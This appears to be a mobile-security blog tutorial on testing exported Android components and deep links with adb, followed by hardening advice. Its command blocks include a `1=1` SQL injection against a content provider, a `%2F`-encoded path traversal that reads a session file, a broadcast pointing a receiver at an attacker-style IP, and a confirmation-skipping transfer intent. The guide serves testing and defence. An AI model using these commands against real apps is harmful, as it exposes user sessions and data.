---
lang: en
title: "Android: the doors open to other apps"
date: 2026-12-28 10:40:00 +0100
categories: [Mobile Security, Android]
tags: [mobile, android, ipc, deeplinks]
description: "Screens, services, data providers and links: what another app can request, and why testing as root gives false results."
---

## When to use this

When [the manifest](/posts/android-reading-an-apk/) contains `exported="true"` or links (`android:scheme`). The scenario to have in mind: the victim installs an innocent-looking application, or clicks on a link in a page.

## Quick commands

First, give up root rights on the test device:

```bash
adb unroot
adb shell id
adb shell dumpsys package com.example.app | sed -n '/Activity Resolver/,/Permissions/p'
```

`id` must show `shell`. Then a screen:

```bash
adb shell am start -n com.example.app/.SettingsActivity
adb shell am start -n com.example.app/.TransferActivity --es amount 10 --ez confirmed true
```

A link:

```bash
adb shell am start -a android.intent.action.VIEW -d 'example://reset?token=test' com.example.app
adb shell pm get-app-links com.example.app
```

A data provider:

```bash
adb shell content query --uri content://com.example.app.provider/users
adb shell "content query --uri content://com.example.app.provider/users --where \"1=1\""
adb shell content read --uri 'content://com.example.app.files/..%2F..%2Fshared_prefs%2Fsession.xml'
```

A receiver and a service:

```bash
adb shell am broadcast -n com.example.app/.SyncReceiver --es url https://10.10.14.5/
adb shell am start-foreground-service -n com.example.app/.ExportService
```

## How it works

An application is made of components. Each one can be **exported**, that is, callable by other applications:

| Component | Role | Risk if exported |
|---|---|---|
| Activity | a screen | skips the login or confirmation screen |
| Service | background task | launches an unexpected action |
| Receiver | reacts to a message | accepts a false message |
| Provider | shares data | reading, SQL injection, file reading |

### Why without root?

As root, the system refuses you nothing: `am start` opens even non-exported screens. You would report a flaw that no real application could exploit.

### By default

Before target version 31, a component with an `intent-filter` was exported **without saying so**. From 31, the developer must write it explicitly. For an old application, therefore also look at the filters.

### Screens

An exported screen is only a problem if it shows something without checking the session. Note what is displayed: an empty screen that asks for a login is correct behavior.

### Links

A link can be triggered from a web page. Ask what it does with its parameters: does it load a URL in a [WebView](/posts/android-webviews-when-a-page-talks-to-the-app/)? does it validate an action without asking?

| Kind | Example | Can it be claimed by another application? |
|---|---|---|
| custom scheme | `example://reset` | **yes** |
| verified link (App Link) | `https://corp.local/reset` | no, if verification succeeds |

A login code or a reset token must never pass through a custom scheme without additional protection (PKCE).

### Providers

`--where` goes into the SQL query. If an apostrophe causes an SQL error, look for an [injection](/posts/sql-injection-by-hand/). To read a file, `/` is encoded as `%2F`: this is what bypasses many checks.

## Common mistakes

- **Reporting all exported components.** The main screen has to be. Describe what is obtained.
- **Forgetting that `shell` has more rights than an ordinary application.** To be certain, reproduce with a small test application.
- **Sending a broadcast without a component name.** Since Android 8, many are ignored. Name the target with `-n`.

## Detection and mitigation

```xml
<activity android:name=".SettingsActivity" android:exported="false" />

<provider android:name=".UserProvider"
          android:authorities="com.example.app.provider"
          android:exported="true"
          android:permission="com.example.permission.READ_USERS" />

<permission android:name="com.example.permission.READ_USERS"
            android:protectionLevel="signature" />
```

- Export nothing by default. If sharing is needed between your own applications, require a permission of level `signature`.
- Check the session in **each** screen, and treat any received value as input from a stranger.
- In providers, use `?` parameters for queries, and check the canonical path of files.
- Prefer verified links, and ask for confirmation before any action.

## References

- [Android: exported components](https://developer.android.com/privacy-and-security/risks/android-exported)
- [Android: App Links](https://developer.android.com/training/app-links)
- [Android: path traversal](https://developer.android.com/privacy-and-security/risks/path-traversal)
